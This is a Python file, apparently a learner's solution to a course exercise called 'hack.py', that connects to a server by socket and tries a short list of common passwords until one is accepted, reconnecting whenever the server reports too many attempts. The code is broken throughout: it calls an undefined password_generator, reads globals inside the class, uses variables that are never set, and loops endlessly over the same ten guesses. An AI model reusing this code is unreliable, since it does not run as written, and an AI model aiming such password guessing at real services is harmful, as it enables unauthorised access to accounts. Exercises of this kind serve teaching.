# Your program should connect to the server using an IP address and a port from the command line arguments.
# You can use socket module to create this program.

# Objectives
# Your program will receive command line arguments in this order:
# IP address
# port
# message for sending
# > python hack.py 127.0.0.1 9090 qwerty

import sys
import socket

class PasswordTester:
    def __init__(self, ip_adress, port):
        self.ip_adress = ip_adress
        self.port = port
        # creating the socket
        self.client_socket = socket.socket()

        # Connect to a host and a port using the socket.
        self.address = (parameters['ip_adress'], parameters['port'])
        self.client_socket.connect(self.address)

    def refresh_connection(self):
        self.client_socket.close()
        self.client_socket = socket.socket()
        self.client_socket.connect(self.address)

    def test_password(self, password_to_test):
        # converting to bytes
        data = password_to_test.encode()
        # sending through socket
        self.client_socket.send(data)

        # Receive the server’s response.
        response = self.client_socket.recv(1024)
        # decoding from bytes to string
        response = response.decode()
        if response == 'Too many attempts':
            self.refresh_connection()
            return self.test_password(password_to_test)
        elif response != 'Connection success':
            return False
        else:
            return True

        '''If the password is correct, you will receive the Connection success! message 
                from the server. Otherwise, you will receive the Wrong password! message. 
                The server itself cannot receive more than a million attempts, 
                so if your program works indefinitely, you will see the unfortunate message 
                Too many attempts.'''

class PaswordGenerator:
    def __init__(self):
        self.passwords = ['password', '123456', 'qwerty', 'admin', 'password123', '12345678', 'qwerty123', 'admin123', 'password1234', '123456789']
        self.index = 0

    def next(self):
        password = self.passwords[self.index]
        self.index += 1
        if self.index >= len(self.passwords):
            self.index = 0
        return password

args = sys.argv  # we get the list of arguments from command line
# print('Arguments:', args)
parameters = {'ip_adress': args[1], 'port': int(args[2])}
# print(parameters)

my_hacker = PasswordTester(parameters['ip_adress'], parameters['port'])

while True:
    password = password_generator.next()
    if my_hacker.test_password(password):
        print(password)
        break

# Send a message from the third command line argument to the host using the socket.
message = parameters['message_for_sending']

# Print the server’s response.
print(response)

# Close the socket.
client_socket.close()
